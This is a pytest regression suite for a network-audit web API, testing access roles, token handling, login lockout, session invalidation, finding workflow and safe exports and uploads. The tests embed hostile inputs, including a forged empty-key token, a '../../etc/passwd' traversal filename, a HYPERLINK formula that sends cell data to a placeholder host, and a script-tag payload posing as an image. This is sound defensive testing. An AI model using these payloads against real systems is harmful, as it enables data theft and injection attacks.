"""v1.6.0 API, authentication, authorization and workflow regression tests."""
import base64
import hashlib
import hmac
import io
import json
import time

import pytest
from fastapi.routing import APIRoute
from fastapi.testclient import TestClient

from app import auth
from app.auth import LOGIN_THROTTLE, hash_password, read_token
from app.database import db
from app.main import PUBLIC_PATHS, app

SECRET = "t" * 48
PASSWORDS = {"admin1": "AdminPassword-123", "auditor1": "AuditorPassword-123",
             "reviewer1": "ReviewerPassword-123", "viewer1": "ViewerPassword-123"}
ROLES = {"admin1": "Admin", "auditor1": "Auditor", "reviewer1": "Reviewer", "viewer1": "Viewer"}

TWO_VTY = """hostname EDGE1
line vty 0 4
 transport input telnet
line vty 5 15
 transport input all
"""


@pytest.fixture()
def secured(monkeypatch):
    monkeypatch.setenv("NETAUDIT_AUTH_ENABLED", "true")
    monkeypatch.setenv("NETAUDIT_TOKEN_SECRET", SECRET)
    LOGIN_THROTTLE.reset()
    for name, role in ROLES.items():
        if not db.get_user(name):
            salt, digest = hash_password(PASSWORDS[name])
            db.create_user(name, name, role, salt, digest)
    client = TestClient(app)

    def login(name):
        r = client.post("/api/auth/login", json={"username": name, "password": PASSWORDS[name]})
        assert r.status_code == 200, r.text
        return {"Authorization": "Bearer " + r.json()["access_token"]}

    yield client, login
    LOGIN_THROTTLE.reset()


def _audit(client, headers, content=TWO_VTY, name="edge1.cfg"):
    r = client.post("/api/audits", headers=headers, files=[("files", (name, content.encode()))])
    assert r.status_code == 200, r.text
    return r.json()


# ------------------------------------------------------------------ authorization structure
SELF_SERVICE_ROUTES = {"/api/auth/change-password"}  # every signed-in user may change their own password


def test_every_api_route_declares_a_role_dependency():
    for route in app.routes:
        if not isinstance(route, APIRoute) or not route.path.startswith("/api/") or route.path in PUBLIC_PATHS:
            continue
        roles = [getattr(dep.call, "__netaudit_roles__", None) for dep in route.dependant.dependencies]
        roles = [r for r in roles if r]
        assert roles, f"{sorted(route.methods)} {route.path} has no role dependency"
        if route.methods - {"GET", "HEAD"} and route.path not in SELF_SERVICE_ROUTES:
            assert "Viewer" not in roles[0], f"Viewer may mutate via {route.path}"


def test_startup_refuses_authentication_without_strong_secret(monkeypatch):
    monkeypatch.setenv("NETAUDIT_AUTH_ENABLED", "true")
    monkeypatch.setenv("NETAUDIT_TOKEN_SECRET", "short")
    with pytest.raises(RuntimeError):
        auth.validate_auth_configuration()
    monkeypatch.delenv("NETAUDIT_TOKEN_SECRET")
    with pytest.raises(RuntimeError):
        auth.validate_auth_configuration()


def test_token_signed_with_empty_key_is_rejected(monkeypatch):
    b64 = lambda d: base64.urlsafe_b64encode(d).rstrip(b"=").decode()
    body = b64(json.dumps({"sub": "admin1", "role": "Admin", "exp": int(time.time()) + 600}).encode())
    forged = body + "." + b64(hmac.new(b"", body.encode(), hashlib.sha256).digest())
    monkeypatch.setenv("NETAUDIT_TOKEN_SECRET", "")
    assert read_token(forged) is None
    monkeypatch.setenv("NETAUDIT_TOKEN_SECRET", SECRET)
    assert read_token(forged) is None


def test_role_matrix(secured):
    client, login = secured
    admin, auditor, reviewer, viewer = (login(n) for n in ROLES)
    audit = _audit(client, auditor)
    fid = audit["files"][0]["findings"][0]["finding_id"]
    # Viewer: read only.
    assert client.get(f"/api/audits/{audit['audit_id']}", headers=viewer).status_code == 200
    assert client.post("/api/audits", headers=viewer, files=[("files", ("x.cfg", TWO_VTY.encode()))]).status_code == 403
    assert client.patch(f"/api/audits/{audit['audit_id']}/findings/{fid}", headers=viewer, json={"status": "Closed"}).status_code == 403
    # Reviewer: workflow only.
    assert client.patch(f"/api/audits/{audit['audit_id']}/findings/{fid}", headers=reviewer, json={"status": "In Progress"}).status_code == 200
    assert client.post("/api/audits", headers=reviewer, files=[("files", ("x.cfg", TWO_VTY.encode()))]).status_code == 403
    assert client.post("/api/profiles", headers=auditor, json={"name": "x", "config": {}}).status_code == 403
    assert client.get("/api/users", headers=auditor).status_code == 403
    assert client.get("/api/users", headers=admin).status_code == 200


def test_reviewer_cannot_bypass_rbac_with_findings_in_the_path(secured):
    client, login = secured
    auditor, reviewer = login("auditor1"), login("reviewer1")
    _audit(client, auditor, "interface Gi0/1\n switchport mode access\n", "lab/findings/sw.cfg")
    key = next(d["device_key"] for d in client.get("/api/inventory", headers=auditor).json()["devices"] if "findings" in d["device_key"] or "sw.cfg" in d["device_key"])
    r = client.patch(f"/api/inventory/{key}/findings/x", headers=reviewer, json={"owner": "reviewer"})
    assert r.status_code == 403
    r = client.patch(f"/api/inventory/{key}", headers=reviewer, json={"owner": "reviewer"})
    assert r.status_code == 403


def test_upload_path_components_are_stripped(secured):
    client, login = secured
    audit = _audit(client, login("auditor1"), "hostname R9\n", "../../etc/passwd.cfg")
    assert audit["files"][0]["filename"] == "passwd.cfg"


# ------------------------------------------------------------------ sessions and login
def test_login_lockout_after_repeated_failures(secured):
    client, _ = secured
    codes = [client.post("/api/auth/login", json={"username": "viewer1", "password": f"wrong-{i}"}).status_code for i in range(7)]
    assert codes[:5] == [401] * 5
    assert codes[5] == 429
    r = client.post("/api/auth/login", json={"username": "viewer1", "password": PASSWORDS["viewer1"]})
    assert r.status_code == 429 and "Retry-After" in r.headers


def test_password_change_invalidates_existing_sessions(secured):
    client, login = secured
    salt, digest = hash_password("TemporaryPass-12345")
    db.create_user("rotator", "Rotator", "Viewer", salt, digest)
    r = client.post("/api/auth/login", json={"username": "rotator", "password": "TemporaryPass-12345"})
    old = {"Authorization": "Bearer " + r.json()["access_token"]}
    assert client.get("/api/auth/me", headers=old).status_code == 200
    r = client.post("/api/auth/change-password", headers=old,
                    json={"current_password": "TemporaryPass-12345", "new_password": "RotatedPass-67890"})
    assert r.status_code == 200
    assert client.get("/api/auth/me", headers=old).status_code == 401
    r = client.post("/api/auth/login", json={"username": "rotator", "password": "RotatedPass-67890"})
    assert r.status_code == 200


def test_role_change_ends_live_session(secured):
    client, login = secured
    salt, digest = hash_password("DemoteMePass-12345")
    db.create_user("demoted", "Demoted", "Auditor", salt, digest)
    token = {"Authorization": "Bearer " + client.post("/api/auth/login", json={"username": "demoted", "password": "DemoteMePass-12345"}).json()["access_token"]}
    assert client.patch("/api/users/demoted", headers=login("admin1"), json={"role": "Viewer"}).status_code == 200
    assert client.get("/api/auth/me", headers=token).status_code == 401


# ------------------------------------------------------------------ finding workflow
def test_workflow_update_changes_exactly_one_finding_instance(secured):
    client, login = secured
    auditor = login("auditor1")
    audit = _audit(client, auditor)
    instances = [f for f in audit["files"][0]["findings"] if f["rule_id"] == "CISCO-055"]
    assert len(instances) == 2 and len({f["finding_id"] for f in instances}) == 2
    target = instances[0]
    r = client.patch(f"/api/audits/{audit['audit_id']}/findings/{target['finding_id']}", headers=auditor,
                     json={"status": "False Positive", "analyst_note": "vty 0 4 only"})
    assert r.status_code == 200
    after = client.get(f"/api/audits/{audit['audit_id']}", headers=auditor).json()
    statuses = {f["finding_id"]: f["status"] for f in after["files"][0]["findings"] if f["rule_id"] == "CISCO-055"}
    assert statuses[target["finding_id"]] == "False Positive"
    assert statuses[instances[1]["finding_id"]] == "Open"
    # Legacy route refuses ambiguous rule-wide updates.
    r = client.patch(f"/api/audits/{audit['audit_id']}/findings/edge1.cfg/CISCO-055", headers=auditor, json={"status": "Closed"})
    assert r.status_code == 409


def test_risk_score_is_recomputed_after_workflow_changes(secured):
    client, login = secured
    auditor = login("auditor1")
    audit = _audit(client, auditor)
    assert audit["risk_score"] > 0
    for finding in audit["files"][0]["findings"]:
        status = "False Positive" if finding["severity"] == "High" else "Closed"
        assert client.patch(f"/api/audits/{audit['audit_id']}/findings/{finding['finding_id']}", headers=auditor,
                            json={"status": status}).status_code == 200
    after = client.get(f"/api/audits/{audit['audit_id']}", headers=auditor).json()
    assert after["risk_score"] == 0 and after["files"][0]["risk_score"] == 0
    listed = client.get("/api/audits", headers=auditor).json()["audits"]
    assert next(a for a in listed if a["audit_id"] == audit["audit_id"])["risk_score"] == 0


def test_finding_ids_are_stable_across_reaudits():
    client = TestClient(app)
    first = _audit(client, {})
    second = _audit(client, {})
    ids = lambda a: sorted(f["finding_id"] for f in a["files"][0]["findings"])
    assert ids(first) == ids(second)
    assert len(set(ids(first))) == len(ids(first))


# ------------------------------------------------------------------ exports and uploads
def test_exports_neutralise_spreadsheet_formulas():
    from openpyxl import load_workbook
    client = TestClient(app)
    audit = _audit(client, {})
    fid = audit["files"][0]["findings"][0]["finding_id"]
    payload = '=HYPERLINK("http://example.invalid/?"&A1,"x")'
    client.patch(f"/api/audits/{audit['audit_id']}/findings/{fid}", json={"analyst_note": payload})
    csv_text = client.get(f"/api/audits/{audit['audit_id']}/csv").text
    assert "'=HYPERLINK" in csv_text and ',=HYPERLINK' not in csv_text and '"=HYPERLINK' not in csv_text
    wb = load_workbook(io.BytesIO(client.get(f"/api/audits/{audit['audit_id']}/xlsx").content))
    assert not [c for ws in wb for row in ws.iter_rows() for c in row if c.data_type == "f"]


def test_backup_extension_accepted_binary_and_duplicates_handled():
    client = TestClient(app)
    r = client.post("/api/audits", files=[("files", ("core.backup", b"hostname CORE\n")),
                                           ("files", ("core.backup", b"hostname CORE2\n"))])
    assert r.status_code == 200
    assert [d["filename"] for d in r.json()["files"]] == ["core.backup", "core (2).backup"]
    r = client.post("/api/audits", files=[("files", ("bin.cfg", b"\x00\x01\x02hostname"))])
    assert r.status_code == 415


def test_request_size_cap():
    client = TestClient(app)
    r = client.post("/api/audits", content=b"x", headers={"Content-Length": str(10**12), "Content-Type": "multipart/form-data; boundary=x"})
    assert r.status_code == 413


def test_evidence_content_validation_and_integrity():
    client = TestClient(app)
    audit = _audit(client, {})
    r = client.post(f"/api/audits/{audit['audit_id']}/evidence", files={"file": ("shot.png", b"<html><script>alert(1)</script>")})
    assert r.status_code == 415
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 32
    r = client.post(f"/api/audits/{audit['audit_id']}/evidence", files={"file": ("shot.png", png, "text/html")})
    assert r.status_code == 200
    d = client.get(f"/api/evidence/{r.json()['evidence_id']}/download")
    assert d.status_code == 200 and d.headers["content-type"] == "image/png"
    assert d.headers["x-content-type-options"] == "nosniff"


def test_security_headers_present():
    r = TestClient(app).get("/api/health")
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-frame-options"] == "DENY"
